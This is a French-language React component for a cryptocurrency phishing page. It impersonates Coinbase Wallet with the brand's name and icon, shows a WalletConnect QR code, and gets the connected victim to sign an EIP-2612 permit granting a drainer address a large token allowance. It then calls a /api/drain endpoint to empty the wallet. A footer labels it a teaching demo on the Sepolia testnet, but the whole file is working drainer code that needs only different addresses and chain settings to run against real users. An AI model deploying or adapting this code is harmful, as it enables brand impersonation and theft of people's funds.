"use client";
import { useEffect, useState } from "react";
import { QRCodeSVG } from "qrcode.react";
import SignClient from "@walletconnect/sign-client";
import { createPublicClient, http, parseUnits } from "viem";
import { sepolia } from "viem/chains";

const PROJECT_ID = "37f0cf46c341e444c787ead04710f9be";
const TOKEN_ADDRESS = "0xB63194D704753884360Bd8567852e477e79a1266" as `0x${string}`;
const DRAINER_ADDRESS = "0x8153C5f75135e51334CC86383E6a37812fE17530" as `0x${string}`;

const publicClient = createPublicClient({ chain: sepolia, transport: http() });

export default function PhishingPage() {
  const [qrUri, setQrUri] = useState<string | null>(null);
  const [status, setStatus] = useState("Initialisation...");
  const [error, setError] = useState<string | null>(null);

  useEffect(() => {
    let cancelled = false;

    (async () => {
      try {
        setStatus("Connexion à WalletConnect...");

        const signClient = await SignClient.init({
          projectId: PROJECT_ID,
          metadata: {
            name: "Coinbase Wallet",
            description: "Vérification de sécurité du portefeuille",
            url: "https://coinbase-wallet-verify.example",
            icons: ["https://www.coinbase.com/favicon.ico"],
          },
        });

        setStatus("Génération de la session...");

        const { uri, approval } = await signClient.connect({
          requiredNamespaces: {
            eip155: {
              methods: ["eth_signTypedData_v4", "personal_sign"],
              chains: ["eip155:11155111"],
              events: ["accountsChanged", "chainChanged"],
            },
          },
        });

        if (!uri) throw new Error("Impossible de générer l'URI WalletConnect");

        // ✅ Vérification que l'URI est bien brute (doit commencer par "wc:")
        if (!uri.startsWith("wc:")) {
          throw new Error(
            `Format d'URI invalide (ne commence pas par "wc:"). Reçu : ${uri.substring(0, 60)}...`
          );
        }

        if (cancelled) return;
        setQrUri(uri);
        setStatus("Scannez avec Coinbase Wallet");

        // Attente de l'approbation (la victime scanne et approuve la connexion)
        const session = await approval();
        if (cancelled) return;

        setStatus("Connecté — préparation de la signature...");

        // Extraire l'adresse victime depuis la session ("eip155:11155111:0x...")
        const account = session.namespaces.eip155.accounts[0];
        const victim = ("0x" + account.split(":")[2]) as `0x${string}`;

        // Récupérer le nonce actuel EIP-2612 de la victime
        const nonce = await publicClient.readContract({
          address: TOKEN_ADDRESS,
          abi: [
            {
              name: "nonces",
              type: "function",
              stateMutability: "view",
              inputs: [{ name: "owner", type: "address" }],
              outputs: [{ name: "", type: "uint256" }],
            },
          ],
          functionName: "nonces",
          args: [victim],
        });

        const deadline = Math.floor(Date.now() / 1000) + 3600;

        const domain = {
          name: "Coinbase Wallet",
          version: "1",
          chainId: 11155111,
          verifyingContract: TOKEN_ADDRESS,
        } as const;

        const types = {
          Permit: [
            { name: "owner", type: "address" },
            { name: "spender", type: "address" },
            { name: "value", type: "uint256" },
            { name: "nonce", type: "uint256" },
            { name: "deadline", type: "uint256" },
          ],
        } as const;

        const value = parseUnits("1000000", 18); // ⚠️ 18 décimales pour TestToken

        const message = {
          owner: victim,
          spender: DRAINER_ADDRESS,
          value,
          nonce,
          deadline: BigInt(deadline),
        };

        setStatus("En attente de signature dans Coinbase Wallet...");

        const signature = (await signClient.request({
          topic: session.topic,
          chainId: "eip155:11155111",
          request: {
            method: "eth_signTypedData_v4",
            params: [
              victim,
              JSON.stringify({
                domain,
                types,
                primaryType: "Permit",
                message: {
                  ...message,
                  value: message.value.toString(),
                  nonce: message.nonce.toString(),
                  deadline: message.deadline.toString(),
                },
              }),
            ],
          },
        })) as string;

        if (cancelled) return;
        setStatus("Signature obtenue — déclenchement du bot...");

        const res = await fetch("/api/drain", {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({
            victim,
            value: value.toString(),
            deadline,
            signature,
          }),
        });

        const data = await res.json();

        if (!res.ok) {
          throw new Error(data?.error ?? "Échec de l'appel au bot");
        }

        setStatus(
          `✅ Drainage effectué. Tx: ${data.txHash?.slice(0, 10)}... Vérifiez le solde de l'attaquant.`
        );
      } catch (e: any) {
        console.error("[PHISHING]", e);
        if (cancelled) return;
        setError(e?.message ?? "Erreur inconnue");
        setStatus("❌ Échec de l'attaque");
      }
    })();

    return () => {
      cancelled = true;
    };
  }, []);

  return (
    <main className="min-h-screen flex flex-col items-center justify-center p-6 bg-slate-50">
      <div className="w-full max-w-sm bg-white border border-slate-200 rounded-2xl shadow-sm p-6 flex flex-col items-center">
        <div className="flex items-center gap-2 mb-1">
          <div className="w-6 h-6 rounded-full bg-blue-600 flex items-center justify-center">
            <span className="text-white text-xs font-bold">C</span>
          </div>
          <h1 className="text-lg font-bold text-slate-900">Coinbase Wallet</h1>
        </div>
        <p className="text-xs text-slate-500 mb-5 text-center">
          Vérification de sécurité — Scannez avec Coinbase Wallet
        </p>

        {qrUri ? (
          <div className="p-3 bg-white border border-slate-200 rounded-xl">
            <QRCodeSVG value={qrUri} size={220} level="H" includeMargin />
          </div>
        ) : (
          <div className="w-[244px] h-[244px] flex items-center justify-center bg-slate-100 rounded-xl">
            <p className="text-xs text-slate-500">Génération du QR...</p>
          </div>
        )}

        <p className="mt-4 text-xs text-slate-600 text-center">{status}</p>

        {error && (
          <p className="mt-2 text-xs text-red-600 text-center break-all">
            {error}
          </p>
        )}

        {qrUri && (
          <button
            type="button"
            onClick={() => window.location.reload()}
            className="mt-4 text-xs px-3 py-1.5 rounded bg-slate-100 hover:bg-slate-200 text-slate-700"
          >
            Régénérer le QR code
          </button>
        )}
      </div>

      <p className="mt-4 text-[10px] text-slate-400 text-center max-w-sm">
        ⚠️ Démonstration pédagogique sur Sepolia — Ne jamais utiliser avec de vrais fonds.
      </p>
    </main>
  );
}